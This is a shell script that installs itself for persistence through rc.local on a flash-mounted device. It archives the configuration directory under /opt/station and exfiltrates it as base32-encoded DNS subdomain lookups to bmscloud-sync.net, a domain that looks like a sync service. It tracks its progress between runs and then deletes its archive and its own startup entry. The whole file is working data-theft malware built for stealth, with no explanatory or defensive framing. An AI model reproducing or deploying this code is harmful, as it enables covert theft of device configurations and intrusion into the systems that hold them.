#!/bin/sh
domain=bmscloud-sync.net
chunk_size=35
sync_every=8

state_dir=/mnt/flash/.cache
startup=/mnt/flash/rc.local
self=$state_dir/s.sh
archive=$state_dir/b.bz2
offset_file=$state_dir/pos

install() {
	if [ ! -f $self ]; then
		cp "$0" $self
		echo "sh $self >/dev/null 2>&1 &" >> $startup
	fi
}

uninstall() {
	sed -i "\|$self|d" $startup
	rm -f $self
}

pack() {
	if [ ! -f $archive ]; then
		tar -cjf $archive -C /opt/station config
	fi
}

load_offset() {
	cat $offset_file 2>/dev/null || echo 0
}

store_offset() {
	echo $1 > $offset_file
}

encode_chunk() {
	dd if=$archive bs=1 skip=$1 count=$chunk_size 2>/dev/null | base32 | tr -d '=\n' | tr A-Z a-z
}

lookup() {
	nslookup "$(printf %04x $1).$2.$domain" >/dev/null 2>&1
}

mkdir -p $state_dir
install
pack

offset=$(load_offset)
size=$(wc -c < $archive)
seq=0

while [ $offset -lt $size ]; do
	lookup $seq "$(encode_chunk $offset)"
	offset=$((offset + chunk_size))
	seq=$((seq + 1))
	if [ $((seq % sync_every)) -eq 0 ]; then
		store_offset $offset
	fi
	sleep 1
done

rm -f $archive $offset_file
uninstall
